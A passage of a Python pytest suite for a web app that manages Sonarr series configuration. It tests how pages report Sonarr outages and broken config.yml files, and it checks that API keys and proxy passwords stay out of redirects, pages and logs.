    offer was hand-editing config.yml, which is live shared state this
    container also writes. Refused at the write instead, with the usual
    one-sentence banner. What decides is the file as it stands now, not the
    config this request was drawn from (configwriter.add_source_to_series).

    Which is the only way left to get here: the page stopped offering the
    button (see above), so a press means the file filled up after the page it
    came from was drawn — exactly the gap this refusal is for."""
    client, config_path, _ = web_client
    _in_sonarr(1)
    _manage_state(tmp_path / "manage.json", candidates=[_alternate()])
    full = _full_series(1)
    config_path.write_text(full, encoding="utf-8")

    resp = client.post("/manage/source",
                       data={"platform": "curiositystream", "key": "4242"})

    assert resp.status_code == 302
    assert "already+has+4+sources" in resp.headers["Location"]
    assert "back+to+3+before+another+goes+on" in resp.headers["Location"]
    assert config_path.read_text(encoding="utf-8") == full, "refused before any write"


def test_a_second_source_that_cannot_be_written_says_why(web_client, tmp_path, monkeypatch):
    client, _, _ = web_client
    _in_sonarr(1)
    _manage_state(tmp_path / "manage.json", candidates=[_alternate()])
    monkeypatch.setattr(web_module.manage_module, "wire",
                        lambda *a, **k: (False, "config.yml is read-only"))

    resp = client.post("/manage/source",
                       data={"platform": "curiositystream", "key": "4242"})

    assert resp.status_code == 302
    assert "problem=config.yml+is+read-only" in resp.headers["Location"]


# ── with Sonarr down ────────────────────────────────────────────────────────
#
# /manage has rendered without Sonarr since its library sections existed. Every
# other page that asks Sonarr anything asked it unguarded and was a 500 while
# it was down, stopped for an upgrade, or answering 401 to a changed key.


class _SonarrError(Exception):
    """requests' HTTPError, near enough: the status is on .response."""

    def __init__(self, status):
        super().__init__(f"{status} Server Error for url: http://sonarr.invalid/api/v3/series")
        self.response = types.SimpleNamespace(status_code=status)


@pytest.fixture
def sonarr_down(monkeypatch):
    def refused(self, *a, **k):
        raise ConnectionError("[Errno 111] Connection refused")

    for name in ("all_series", "series_by_tvdb", "progress", "progress_many",
                 "cutoff_unmet_counts"):
        monkeypatch.setattr(_FakeSonarr, name, refused)


def test_the_tracked_list_renders_without_sonarr_and_says_why(web_client, sonarr_down):
    """What it lists is config.yml's and what each row says happened is the
    status cache's, so only the titles and counts need Sonarr."""
    client, _, status_path = web_client
    store = StatusStore(status_path)
    store.record(1, [_result(status="grabbed")])
    store.save()

    resp = client.get("/")
    body = " ".join(resp.get_data(as_text=True).split())

    assert resp.status_code == 200
    assert _codes(_note_with(body, "ConnectionError")) == _NOT_RUNNING
    # the row is listed, with its run's import counted
    assert 'href="/series/1/edit"' in body
    assert _said_count(_status_cell(body), "check") == [1]
    assert _flags(body) == 0, "unknown, not gone"
    # no row's: the strip's, for every series, asks Sonarr nothing (web.run_every)
    assert 'action="/run/1"' not in body


@pytest.mark.parametrize("method, url, data", [
    ("get", "/discover", None),
    ("get", "/series/2", None),
    ("get", "/series/1/edit", None),
    ("post", "/series/2", {"source_count": "1", "s1_type": "iview", "s1_value": "x",
                           "confirm": "1"}),
    ("post", "/series/1/edit", {"source_count": "1", "s1_type": "iview", "s1_value": "x",
                                "confirm": "1"}),
    ("post", "/run/1", None),
])
def test_a_page_that_needs_sonarr_says_it_didnt_answer(web_client, sonarr_down, method, url,
                                                       data):
    client, config_path, _ = web_client
    before = config_path.read_bytes()

    resp = getattr(client, method)(url, data=data)
    body = " ".join(resp.get_data(as_text=True).split())
    said = _said_as_text(str(web_module._sonarr_failed(ConnectionError()).said) + ".")

    assert resp.status_code == 502
    assert "ConnectionError" in _error(body)
    assert _codes(re.search(r'<div class="empty">(.*?)</div>', body).group(1)) == _NOT_RUNNING, \
        "and what to check"
    # after a form or a button the error line says that nothing changed, ahead
    # of how Sonarr failed; a page that was only read says how it failed alone
    assert _error(body).endswith(said)
    assert (_error(body) != said) is (method == "post")
    assert config_path.read_bytes() == before
    assert runrequest.pending(web_client[1].parent / "requests.json") == []


def test_a_fetch_button_pressed_with_sonarr_down_writes_nothing(web_client, tmp_path,
                                                                sonarr_down):
    client, config_path, _ = web_client
    before = config_path.read_bytes()
    _manage_state(tmp_path / "manage.json", candidates=[_alternate()])

    resp = client.post("/manage/source", data={"platform": "curiositystream", "key": "4242"})
    said = _said_as_text(str(web_module._sonarr_failed(ConnectionError()).said) + ".")

    assert resp.status_code == 502
    error = _error(resp.get_data(as_text=True))
    assert error.endswith(said) and error != said, "said as a press that changed nothing"
    assert config_path.read_bytes() == before


def test_an_error_answer_is_named_by_its_status(web_client, monkeypatch):
    """A 401 is a changed API key, not Sonarr being off, and the status says so."""
    client, _, _ = web_client

    def unauthorised(self):
        raise _SonarrError(401)

    monkeypatch.setattr(_FakeSonarr, "all_series", unauthorised)

    body = " ".join(client.get("/discover").get_data(as_text=True).split())
    failed = web_module._sonarr_failed(_SonarrError(401))
    no_answer = web_module._sonarr_failed(ConnectionError())

    assert "401" in _error(body)
    # nor in the title or the heading, which said it didn't answer above a
    # line saying what it answered
    assert failed.heading != no_answer.heading
    assert re.search(r"<h1>(.*?)</h1>", body).group(1) == str(failed.heading)
    assert str(no_answer.heading) not in body
    assert _codes(re.search(r'<div class="empty">(.*?)</div>', body).group(1)) == _THE_KEY


def test_the_tracked_list_points_an_error_answer_at_the_key_not_at_running(web_client,
                                                                          monkeypatch):
    """A 401 is Sonarr running and turning the key away, and "check it's
    running" sends the reader to the one thing that isn't wrong."""
    client, _, _ = web_client

    def unauthorised(self, tvdb_id):
        raise _SonarrError(401)

    monkeypatch.setattr(_FakeSonarr, "series_by_tvdb", unauthorised)

    body = " ".join(client.get("/").get_data(as_text=True).split())

    # the key first, and not the check for a Sonarr that isn't running
    assert _codes(_note_with(body, "401")) == _THE_KEY


def test_the_tracked_list_still_says_check_its_running_when_it_didnt_answer(web_client,
                                                                           sonarr_down):
    """And that sonarr.url points at it, which the page Sonarr sends you to
    otherwise said and this didn't: a typo in it is no answer too."""
    client, _, _ = web_client

    body = " ".join(client.get("/").get_data(as_text=True).split())

    assert _codes(_note_with(body, "ConnectionError")) == _NOT_RUNNING


def _answering(monkeypatch, exc):
    """Sonarr, answering every call with `exc`."""
    def answer(self, *a, **k):
        raise exc

    for name in ("all_series", "series_by_tvdb", "progress", "progress_many",
                 "cutoff_unmet_counts"):
        monkeypatch.setattr(_FakeSonarr, name, answer)


# What each answer sends the reader to check. A status means Sonarr, or a proxy
# in front of it, is up, and which status it is decides what's wrong: a 500 is
# past the key and a 404 is the address.
_CHECK = {
    401: _THE_KEY,
    403: _THE_KEY,
    404: _THE_ADDRESS,
    500: [],   # Sonarr's log and its proxy's: no key of ours to name
    503: [],
}


@pytest.mark.parametrize("status", _CHECK)
def test_an_error_answer_sends_the_reader_to_what_that_status_means(web_client, monkeypatch,
                                                                    status):
    client, _, _ = web_client
    _answering(monkeypatch, _SonarrError(status))

    page = " ".join(client.get("/discover").get_data(as_text=True).split())
    banner = " ".join(client.get("/").get_data(as_text=True).split())

    assert str(status) in _error(page)
    # a 500 took the key and a 404 never got as far as asking for one
    assert _codes(re.search(r'<div class="empty">(.*?)</div>', page).group(1)) == _CHECK[status]
    assert _codes(_note_with(banner, str(status))) == _CHECK[status]


def test_something_that_answers_but_not_in_json_is_not_said_to_have_not_answered(web_client,
                                                                                 monkeypatch):
    """A proxy's login page is a 200, and requests raises JSONDecodeError on
    it with no response attached, so it read as no status and no answer."""
    import json

    client, _, _ = web_client
    _answering(monkeypatch, json.JSONDecodeError("Expecting value", "<!doctype html>", 0))

    page = " ".join(client.get("/discover").get_data(as_text=True).split())
    banner = " ".join(client.get("/").get_data(as_text=True).split())
    failed = web_module._sonarr_failed(json.JSONDecodeError("Expecting value", "<!doctype html>", 0))
    no_answer = web_module._sonarr_failed(ConnectionError())

    assert failed.heading != no_answer.heading
    assert re.search(r"<h1>(.*?)</h1>", page).group(1) == str(failed.heading)
    for body in (page, banner):
        assert str(no_answer.heading) not in body
        assert str(failed.said) in body and str(failed.check) in body
    # what it sends the reader to check is the address, not the key
    assert _codes(str(failed.check)) == _THE_ADDRESS


@pytest.mark.parametrize("exc, named, codes", [
    (_SonarrError(401), "401", _THE_KEY),
    (ConnectionError("[Errno 111] Connection refused"), "ConnectionError", _NOT_RUNNING),
], ids=["401", "no-answer"])
def test_manage_says_how_sonarr_failed_and_what_to_check(web_client, tmp_path, monkeypatch,
                                                         exc, named, codes):
    """It said "Sonarr didn't answer" whatever had happened, with nothing to
    check, while the Sonarr page that sends people here named the status and
    the recovery."""
    client, _, _ = web_client
    _manage_state(tmp_path / "manage.json", candidates=[_alternate()])

    def fail(self):
        raise exc

    monkeypatch.setattr(_FakeSonarr, "all_series", fail)

    body = " ".join(client.get("/manage").get_data(as_text=True).split())
    note = _note_with(body, named)

    assert str(web_module._sonarr_failed(exc).said) in note
    assert _codes(note) == codes


# ...and the Add to Sonarr button, which catches Sonarr's failures itself and
# said them with requests' own message. That quotes the URL it asked, and
# response.url keeps a user:password in sonarr.url, for a proxy in front of
# Sonarr: it was in ?problem=, the browser's history and an unauthenticated page.

_PROXIED = "http://tvg:PROXYPASSWORD@sonarr.lan:8989/api/v3"


class _Refused(Exception):
    """requests' HTTPError, near enough, for a Sonarr behind a proxy with a login."""

    def __init__(self, status, path):
        super().__init__(f"{status} Server Error: Nope for url: {_PROXIED}/{path}")
        self.response = types.SimpleNamespace(status_code=status)


class _SonarrThatFails(_FakeSonarr):
    """test_web's Sonarr, plus the calls add_to_sonarr makes, any of which can
    be told to fail."""

    fails: dict = {}

    def _answer(self, call, answer):
        if call in type(self).fails:
            raise type(self).fails[call]
        return answer

    def lookup(self, term):
        return self._answer("lookup", [{"title": "Hard Quiz", "tvdbId": 7, "year": 2016}])

    def series_by_tvdb(self, tvdb_id):
        return self._answer("series_by_tvdb", None)

    def quality_profiles(self):
        return self._answer("quality_profiles", [{"id": 10, "name": "Streaming Rip"}])

    def add_series(self, payload):
        return self._answer("add_series", {**payload, "id": 99})


@pytest.mark.parametrize("call, exc, said, check", [
    ("lookup", _Refused(500, "series/lookup?term=Hard+Quiz"),
     "TVDB lookup failed: Sonarr answered HTTP 500.", "Check Sonarr's own log"),
    ("lookup", ConnectionError(f"Max retries exceeded with url: {_PROXIED}/series/lookup"),
     "TVDB lookup failed: Sonarr didn't answer (ConnectionError).",
     "Check that Sonarr is running"),
    ("lookup", json.JSONDecodeError("Expecting value", "<html>PROXYPASSWORD</html>", 0),
     "TVDB lookup failed: Something answered at sonarr.url, and it wasn't Sonarr's API.",
     "not a proxy's login page"),
    ("series_by_tvdb", _Refused(401, "series?tvdbId=7"),
     "Sonarr answered HTTP 401.", "Check that SONARR_API_KEY in the .env is its API key"),
    ("add_series", _Refused(404, "series"),
     "the add failed: Sonarr answered HTTP 404.", "with its URL Base on the end"),
    # how Sonarr answers an add that fails its validation, with the key that
    # just got the lookup, the check and the profiles through
    ("add_series", _Refused(400, "series"),
     "the add failed: Sonarr answered HTTP 400 and turned the series down.",
     "that manage.root_folder in config.yml is one of Sonarr's root folders"),
], ids=["lookup-500", "lookup-no-answer", "lookup-not-sonarr", "check-401", "add-404", "add-400"])
def test_an_add_that_sonarr_fails_says_how_and_what_to_check_and_never_the_url(
        web_client, tmp_path, monkeypatch, caplog, call, exc, said, check):
    import html
    from urllib.parse import unquote_plus

    client, _, _ = web_client
    settings = web_module.Config.load("config.yml").manage
    settings.root_folder, settings.quality_profile = "/tv", "Streaming Rip"
    monkeypatch.setattr(web_module, "Sonarr", _SonarrThatFails)
    monkeypatch.setattr(_SonarrThatFails, "fails", {call: exc})
    _manage_state(tmp_path / "manage.json",
                  absent=[_row("hard-quiz", "Hard Quiz", real_title="Hard Quiz", kind="series",
                               tvdb_id=7, tvdb_title="Hard Quiz", why="")])

    with caplog.at_level("INFO"):
        resp = client.post("/manage/add", data={"platform": "iview", "key": "hard-quiz"})
        page = client.get(resp.headers["Location"]).get_data(as_text=True)
    banner = html.unescape(" ".join(page.split()))

    error = _error(page)

    assert resp.status_code == 302
    assert said in error
    assert check in error and error.count(", then try again.") == 1
    for where in (unquote_plus(resp.headers["Location"]), page, caplog.text):
        assert "PROXYPASSWORD" not in where
        assert "Server Error" not in where
    if call == "add_series":
        # the key the lookup, the check and the profiles just got through
        assert "SONARR_API_KEY" not in banner


class _Invalid(_Refused):
    """A POST /series that fails Sonarr's validation: a 400 with a list of what
    failed, each with its own errorMessage."""

    def __init__(self, body):
        super().__init__(400, "series")
        self.response = types.SimpleNamespace(status_code=400, json=lambda: body)


@pytest.mark.parametrize("body, reason", [
    ([{"propertyName": "RootFolderPath", "errorMessage": "Root folder '/tv' does not exist",
       "attemptedValue": "/tv", "severity": "error"}],
     ": Root folder '/tv' does not exist. "),
    ([{"errorMessage": "Path '/tv' is not writable by user 'abc'"},
      {"errorMessage": "Path '/tv' is not writable by user 'abc'"},
      {"errorMessage": "Root folder '/tv' does not exist"}],
     ": Path '/tv' is not writable by user 'abc'; Root folder '/tv' does not exist. "),
    # ASP.NET's own shape, for a value it couldn't bind: nothing to quote
    ({"title": "One or more validation errors occurred.", "errors": {"$.x": ["nope"]}},
     " and turned the series down. "),
    ([{"errorMessage": "x" * 5000}], "x" * 200),
], ids=["root-folder", "two-reasons-once-each", "not-a-list", "capped"])
def test_an_add_sonarr_turns_down_quotes_its_reason_and_points_at_the_root_folder(
        web_client, tmp_path, monkeypatch, body, reason):
    """manage.root_folder at /tv and Sonarr's at /tv: the add answered 400,
    and the banner sent the reader to the API key that had just got the lookup,
    the check and the profiles through, and never mentioned the root folder."""
    import html

    client, _, _ = web_client
    settings = web_module.Config.load("config.yml").manage
    settings.root_folder, settings.quality_profile = "/tv", "Streaming Rip"
    monkeypatch.setattr(web_module, "Sonarr", _SonarrThatFails)
    monkeypatch.setattr(_SonarrThatFails, "fails", {"add_series": _Invalid(body)})
    _manage_state(tmp_path / "manage.json",
                  absent=[_row("hard-quiz", "Hard Quiz", real_title="Hard Quiz", kind="series",
                               tvdb_id=7, tvdb_title="Hard Quiz", why="")])

    resp = client.post("/manage/add", data={"platform": "iview", "key": "hard-quiz"})
    page = client.get(resp.headers["Location"]).get_data(as_text=True)
    banner = html.unescape(" ".join(page.split()))

    assert "the add failed: Sonarr answered HTTP 400 and turned the series down" in _error(page)
    assert reason in banner
    assert "manage.root_folder" in banner and "SONARR_API_KEY" not in banner
    assert "attemptedValue" not in banner and "x" * 1000 not in banner


@pytest.mark.parametrize("url", ["/", "/manage", "/discover", "/settings", "/series/2",
                                 "/progress.json"])
def test_a_config_that_is_refused_says_why_instead_of_dropping_the_connection(
        web_client, monkeypatch, url):
    """Config.load refuses a config.yml it can't use with SystemExit, which is
    right for the CLI and wrong in a request: Flask handles Exception, so a
    SystemExit went past it and werkzeug closed the connection with no answer
    at all. `manage: true` is one, and so is a series with no sources."""
    client, _, _ = web_client

    def refuse(path):
        raise SystemExit("series 1 has no sources")

    monkeypatch.setattr(web_module, "Config", types.SimpleNamespace(load=refuse))

    resp = client.get(url)
    body = " ".join(resp.get_data(as_text=True).split())

    assert resp.status_code == 500
    assert "series 1 has no sources" in body
    if url == "/progress.json":
        assert resp.is_json, "the banner's poller parses this one"
    else:
        assert "series 1 has no sources" in _error(body), "said as the page's error"


def test_the_strip_over_a_refused_config_doesnt_say_the_loop_never_checked_in(
        web_client, monkeypatch, tmp_path):
    """The page says a fetch loop that's already running carries on, and the
    strip above it said the loop hadn't checked in yet, whatever it had done.
    Where it checks in is config.yml's to say, so with config.yml unreadable
    that isn't known either way."""
    import html

    client, _, _ = web_client
    # what a loop that has never checked in looks like, to tell this apart from
    never = _strip_state(_rendered(client.get("/").get_data(as_text=True)))
    _write_schedule(tmp_path / "schedule.json")

    def refuse(path):
        raise SystemExit("series 1 has no sources")

    monkeypatch.setattr(web_module, "Config", types.SimpleNamespace(load=refuse))

    body = client.get("/").get_data(as_text=True)
    state = _strip_state(_rendered(body))

    assert "series 1 has no sources" in _error(body), "precondition: the refusal page"
    # not "never checked in", and not the idle the schedule would say either:
    # unknown, with nothing from the schedule on it
    assert state != never
    assert "#i-help" in state and "<time" not in _strip(_rendered(body))[0]


# ...and the commoner ways it breaks with the web container running: a file
# moved away, a hand edit half done, a value Config.load can't convert. None of
# those is a SystemExit, and each was a bare 500 on every page and a traceback
# in the log at every 3-second poll of /progress.json.


class _Unparseable(Exception):
    """PyYAML's error for a quote left open, near enough: its str() quotes the
    line it stopped on, which here is the api key somebody was halfway through."""

    problem, context = "found unexpected end of stream", "while scanning a quoted scalar"

    def __init__(self):
        super().__init__('  api_key: "SECRETAPIKEY\n')
        self.problem_mark = types.SimpleNamespace(line=5, column=0)
        self.context_mark = types.SimpleNamespace(line=3, column=11)


class _Marked(Exception):
    """A PyYAML error whose problem is worded around a piece of the value."""

    context = None

    def __init__(self, problem):
        super().__init__(problem)
        self.problem, self.problem_mark = problem, types.SimpleNamespace(line=5, column=0)


class _UnreadableCharacter(yaml.YAMLError):
    """PyYAML's ReaderError, near enough: a character YAML doesn't allow, and
    no mark, only how far into the text it is."""

    def __init__(self):
        super().__init__()
        self.position, self.character = 0, 0x00


@pytest.fixture
def real_config(web_client, monkeypatch):
    """The real Config.load behind the pages, instead of the fixture's config,
    which can't fail. The suite stubs PyYAML (conftest.py), so what the file
    parses to, or the parse error, is handed over with parses_as()."""
    from reefarr import config as config_mod

    monkeypatch.setenv("SONARR_API_KEY", "key")
    monkeypatch.setattr(web_module, "Config", config_mod.Config)

    def parses_as(result):
        def safe_load(*a, **k):
            if isinstance(result, Exception):
                raise result
            return result

        monkeypatch.setattr(config_mod.yaml, "safe_load", safe_load)

    return parses_as


# What each refusal has to name. Config.load's own words where it is the one
# refusing; where the web module says it, the facts it names (the path, the
# operation that met the wrong kind), which no rewording of the page changes.
# None: the path to config.yml.
_BROKEN = {
    "missing": (None, None),
    "unparseable": (_Unparseable(), "config.yml isn't valid YAML: found unexpected end of "
                                    "stream at line 6, column 1"),
    "unreadable-character": (_UnreadableCharacter(),
                             "config.yml isn't valid YAML: a character YAML doesn't allow "
                             "(U+0000) at line 1, column 1"),
    "nested-too-deep": (RecursionError("maximum recursion depth exceeded"),
                        "config.yml is nested too deep"),
    # an unquoted value starting with * is an alias, and one starting with ! a
    # tag, and PyYAML's problem for either quotes the rest of the value
    "undefined-alias": (_Marked("found undefined alias 'SECRETAPIKEY'"),
                        "config.yml isn't valid YAML: a value starting with * or ! (quote it) "
                        "at line 6, column 1"),
    "unknown-tag": (_Marked("could not determine a constructor for the tag '!SECRETAPIKEY'"),
                    "config.yml isn't valid YAML: a value starting with * or ! (quote it) "
                    "at line 6, column 1"),
    # named, and never echoed (test_config_amounts_refused_by_name): int("lots")
    # said the word back, on the page and in the loop's log
    "not-a-number": ({"max_per_run": "lots"},
                     "config.yml: max_per_run has to be a whole number of 0 or more, "
                     "without quotes round it"),
    "not-a-number-in-manage": ({"manage": {"interval_days": "weekly"}},
                               "config.yml: manage.interval_days has to be a number of 0.01 or "
                               "more, without quotes round it"),
    # the other two kinds _read_config's wrong-kind arm is there for, which its
    # docstring names and nothing else here reaches: an unquoted number where an
    # address goes is .rstrip() on an int (AttributeError), and one where a path
    # goes is Path() of an int (TypeError). Narrowing that arm to ValueError
    # alone put both back to a bare 500 on every page and a traceback in the log
    # at every /progress.json poll, and no other test objected
    "url-not-a-string": ({"sonarr": {"url": 5}}, "rstrip"),
    "staging-dir-not-a-path": ({"staging_dir": 5}, "PathLike"),
    # YAML has a spelling for infinity, and a long enough integer is one too
    # big for a float: int(float("inf")) and float(10**309) are both an
    # OverflowError, which config.number refuses by name before either is tried
    "an-infinite-number": ({"catalogue_limit": float("inf")},
                           "config.yml: catalogue_limit has to be a whole number of 1 or more, "
                           "and infinity and NaN aren't"),
    "a-number-too-big-for-a-float": ({"manage": {"interval_days": 10 ** 309}},
                                     "config.yml: manage.interval_days has to be a number of "
                                     "0.01 or more"),
    # named, and what goes under it: this was "a value of the wrong kind
    # ('str' object has no attribute 'get')", naming nothing
    "not-a-block": ({"sonarr": "http://sonarr:8989"},
                    "config.yml: sonarr: has to be a block of settings, each indented under it "
                    "(url:) as in config.example.yml"),
    # by where it is: this was "an entry with no tvdb_id:", which named none
    "no-tvdb-id": ({"series": [{"sources": [{"type": "iview", "show": "x"}]}]},
                   "config.yml: series: entry 1 has no tvdb_id:"),
    "no-type": ({"series": [{"tvdb_id": 5, "sources": [{"show": "x"}]}]},
                "config.yml: series 5, source 1 has no type:"),
    # a number where the list of them goes. Config.load copied seasons:
    # through untouched, so this reached sonarr._in_scope and came back from
    # _Guarded as "Sonarr didn't answer (TypeError)", on a healthy Sonarr
    "seasons-not-a-list": ({"series": [{"tvdb_id": 2026, "seasons": 2026,
                                        "sources": [{"type": "iview", "show": "x"}]}]},
                           "config.yml: series 2026: seasons: has to be a list of "
                           "season numbers"),
    "source-season-not-a-number": ({"series": [{"tvdb_id": 5, "sources": [
        {"type": "curiositystream", "series": 123, "season": "two"}]}]},
        "config.yml: series 5, source 1: season: has to be a season number"),
    "platforms-not-a-list": ({"manage": {"platforms": "iview"}},
                             "config.yml: manage.platforms: has to be a list of platform names"),
    # the one a deploy produces rather than a hand edit: the new image over a
    # config.yml whose `recon:` block hasn't been renamed yet. The web
    # container has to say what is owed rather than restart-loop behind a
    # connection refused, and this is the fastest read on whether the rewrite
    # of config.yml landed at all
    "still-says-recon": ({"recon": {"platforms": ["iview"]}},
                         "config.yml: recon: is now manage:"),
}


@pytest.mark.parametrize("url", ["/", "/manage", "/progress.json"])
@pytest.mark.parametrize("broken", _BROKEN)
def test_a_config_that_is_missing_or_half_edited_is_the_page_that_says_so(
        web_client, real_config, url, broken):
    import html

    client, config_path, _ = web_client
    parsed, said = _BROKEN[broken]
    if parsed is None:
        config_path.unlink()
    else:
        real_config(parsed)

    resp = client.get(url)
    body = html.unescape(" ".join(resp.get_data(as_text=True).split()))
    said = said or str(config_path)

    assert resp.status_code == 500
    assert said in body
    # /progress.json answers JSON for the banner's poller (config_refused), and
    # every other page is the refusal page saying it
    assert resp.is_json is (url == "/progress.json")
    if not resp.is_json:
        assert said in _error(resp.get_data(as_text=True))
    assert "SECRETAPIKEY" not in body


@pytest.mark.parametrize("broken", ["missing", "unreadable-character"])
def test_a_config_that_is_missing_puts_no_traceback_in_the_log_at_every_poll(
        web_client, real_config, caplog, broken):
    """Every open tab polls /progress.json every 3 seconds (base.html). A NUL
    from an unclean shutdown was a ReaderError traceback at every poll."""
    import logging

    client, config_path, _ = web_client
    parsed, _ = _BROKEN[broken]
    if parsed is None:
        config_path.unlink()
    else:
        real_config(parsed)
    # a real server logs what nothing handled, rather than raising it at the caller
    client.application.testing = False

    with caplog.at_level(logging.ERROR):
        resp = client.get("/progress.json")

    assert resp.status_code == 500
    assert [r.getMessage() for r in caplog.records] == []


# ...and the two ways the *file* won't read, which none of the above can reach:
# every _BROKEN case is handed over by stubbing what the text parses to, and
# these fail in Config.load's read (statefile.read_text), before PyYAML sees a
# byte of it. The read itself fails, which a stubbed safe_load can't produce and
# an unlinked file can't either: that one is the FileNotFoundError arm above
# these two.


_UNREADABLE = {
    # docker-compose bind-mounts /config from the host, and Docker creates a
    # mount path that isn't there as a *directory* — so config.yml moved or
    # renamed on the host reads as one. An OSError and not a FileNotFoundError,
    # so the arm above doesn't have it (PermissionError on Windows).
    "a-directory": (IsADirectoryError(21, "Is a directory"), "(Is a directory)"),
    # the other realistic one: a restore or a chown leaves it root-owned 0600
    # and the container runs as its own uid
    "not-readable": (PermissionError(13, "Permission denied"), "(Permission denied)"),
    # named, with the byte, because the recovery is to save it as UTF-8. Down
    # the wrong-kind arm it read "a value of the wrong kind ('utf-8' codec
    # can't decode byte 0xff in position 0)", which names neither.
    "not-utf8": (UnicodeDecodeError("utf-8", b"\xff", 0, 1, "invalid start byte"), " 1 "),
}


@pytest.fixture
def unreadable_config(real_config, monkeypatch):
    """The real Config.load, over a config.yml whose read raises `boom`."""
    from reefarr import statefile

    def wont_read(boom):
        def raising(path):
            raise boom

        monkeypatch.setattr(statefile, "read_text", raising)

    return wont_read


@pytest.mark.parametrize("url", ["/", "/manage", "/progress.json"])
@pytest.mark.parametrize("broken", _UNREADABLE)
def test_a_config_yml_that_wont_read_at_all_is_the_page_that_says_so(
        web_client, unreadable_config, url, broken):
    import html

    client, _, _ = web_client
    boom, said = _UNREADABLE[broken]
    unreadable_config(boom)

    resp = client.get(url)
    body = html.unescape(" ".join(resp.get_data(as_text=True).split()))

    assert resp.status_code == 500
    if url == "/progress.json":
        # the banner's poller parses this, so it gets JSON, not the page
        assert resp.is_json and resp.get_json()["state"] == "refused"
        assert said in resp.get_json()["said"]
    else:
        assert not resp.is_json
        assert said in _error(resp.get_data(as_text=True))


@pytest.mark.parametrize("broken", _UNREADABLE)
def test_a_config_yml_that_wont_read_puts_no_traceback_in_the_log_at_every_poll(
        web_client, unreadable_config, caplog, broken):
    """The half of the promise these two arms carry: without them an
    IsADirectoryError or a PermissionError goes past Flask as a bare 500, with
    a traceback at every 3-second poll from every open tab."""
    import logging

    client, _, _ = web_client
    unreadable_config(_UNREADABLE[broken][0])
    # a real server logs what nothing handled, rather than raising it at the caller
    client.application.testing = False

    with caplog.at_level(logging.ERROR):
        resp = client.get("/progress.json")

    assert resp.status_code == 500
    assert [r.getMessage() for r in caplog.records] == []


# ── config.yml, read afresh for every request ───────────────────────────────
#
# web_client's Config.load hands every request one object, changed in place by
# the tests that need a setting on, so a _read_config that kept its first read
# passed everything above. This process is the one editing config.yml, and the
# settings the pages act on are promised from the next save or page load, with
# no restart. Through the real Config.load, here, with the stubbed PyYAML
# reading the file as JSON (which is YAML too, and which ruamel writes to).


@pytest.fixture
def config_as_json(web_client, real_config, monkeypatch, tmp_path):
    """Writes config.yml, as JSON, with these settings on top of a working one."""
    from reefarr import config as config_mod
    from reefarr import configwriter

    monkeypatch.setattr(config_mod.yaml, "safe_load", json.loads)
    # A save reads what it is about to write back with PyYAML too
    # (configwriter._reads_back), and ruamel writes the entry it adds as YAML,
    # which json.loads refuses. What these tests ask is what a save probes, not
    # whether the file it wrote is JSON, so the writer's copy of it takes anything.
    monkeypatch.setattr(configwriter, "yaml", types.SimpleNamespace(
        safe_load=lambda text: None, YAMLError=config_mod.yaml.YAMLError))
    _, config_path, _ = web_client

    def write(**settings):
        config_path.write_text(json.dumps({
            "sonarr": {"url": "http://sonarr.invalid"},
            "series": [{"tvdb_id": 1, "sources": [{"type": "iview", "show": "already-configured"}]}],
            "status_cache": str(tmp_path / "status.json"),
            **settings,
        }), encoding="utf-8")

    return write


def test_a_save_probes_by_config_yml_as_it_is_at_that_save(web_client, config_as_json):
    client, _, _ = web_client
    _FakeSonarr.series = [{"tvdbId": 2, "title": "ZeeKay", "monitored": True}]

    probes = []
    for on in (False, True, False):
        config_as_json(validate_playability=on)
        client.post("/series/2", data={"source_count": "1", "s1_type": "youtube",
                                       "s1_value": "https://www.youtube.com/@ZeeKayEducation"})
        probes.append(_FakeCheck.calls[-1]["probes"])

    assert probes == [None, 2, None]


def test_manage_believes_a_read_season_by_config_yml_as_it_is_now(web_client, config_as_json,
                                                                  tmp_path):
    client, _, _ = web_client
    state = tmp_path / "manage.json"
    _manage_state(state, absent=[_row(
        "5001", "Deadly Science (Season 2)", platform="curiositystream",
        real_title="Deadly Science (Season 2)", kind="series", tvdb_id=777,
        tvdb_title="Deadly Science", year=2019, network="CuriosityStream", why="",
        season=2, looked_up="Deadly Science")])

    shown = []
    for reading in (False, True, False):
        config_as_json(manage={"read_seasons": reading, "state_file": str(state)})
        body = " ".join(client.get("/manage").get_data(as_text=True).split())
        # the season, beside the show's name (the TVDB cell's tvdb 777 is the other span)
        shown.append(re.search(r'<span class="tvdb">[^<\d]*\b2</span>', body) is not None)

    assert shown == [False, True, False]


def test_a_key_written_twice_stays_out_of_the_redirect_and_the_page(web_client, tmp_path,
                                                                    caplog):
    """ruamel's problem text for a duplicated key quotes both values, and the
    Fetch button's refusal goes into ?problem=, which is the access log, the
    browser's history and the page. Said by line instead."""
    client, config_path, _ = web_client
    config_path.write_text(_CONFIG_YML.replace(
        "\nseries:", "notify:\n  enabled: false\n  url: https://hooks.example/SECRET1\n"
                     "  url: https://hooks.example/SECRET2\n\nseries:"), encoding="utf-8")
    _in_sonarr(1)
    _manage_state(tmp_path / "manage.json", candidates=[_alternate()])

    with caplog.at_level("INFO"):
        resp = client.post("/manage/source", data={"platform": "curiositystream", "key": "4242"})
        page = client.get(resp.headers["Location"]).get_data(as_text=True)

    assert resp.status_code == 302
    assert "SECRET" not in resp.headers["Location"]
    assert "appears twice" in page
    assert "SECRET" not in page
    assert "SECRET" not in caplog.text


# Two sonarr: blocks, the fixture's and one pasted under it with a real key in.
# PyYAML (Config.load, faked here) takes the second without a word, so every
# page that only reads config.yml works. Every save loads it through ruamel,
# which refuses it, and its message quotes both blocks whole, api key and all.
_TWO_SONARR_BLOCKS = _CONFIG_YML + "\nsonarr:\n  url: http://sonarr.lan:8989\n  api_key: NEWSECRETAPIKEY\n"


@pytest.mark.parametrize("url, data", [
    ("/series/2", {"source_count": "1", "s1_type": "iview", "s1_value": "x", "confirm": "1"}),
    ("/series/1/edit", {"source_count": "1", "s1_type": "iview", "s1_value": "x",
                        "confirm": "1"}),
    ("/settings", {"provider": "youtube", "max_per_run": "3"}),
    ("/settings/sonarr", {"sonarr_web_url": "http://10.0.0.5:8989"}),
], ids=["add", "edit", "settings", "sonarr-address"])
def test_a_save_over_a_key_written_twice_says_which_line_and_nothing_else(web_client, caplog,
                                                                         url, data):
    """Each of these was a bare 500, and the traceback in the web container's
    log quoted both blocks, on every try."""
    import html

    client, config_path, _ = web_client
    config_path.write_text(_TWO_SONARR_BLOCKS, encoding="utf-8")
    _FakeSonarr.series = [{"tvdbId": 1, "title": "Already Configured", "monitored": True},
                          {"tvdbId": 2, "title": "Missing Show", "monitored": True}]
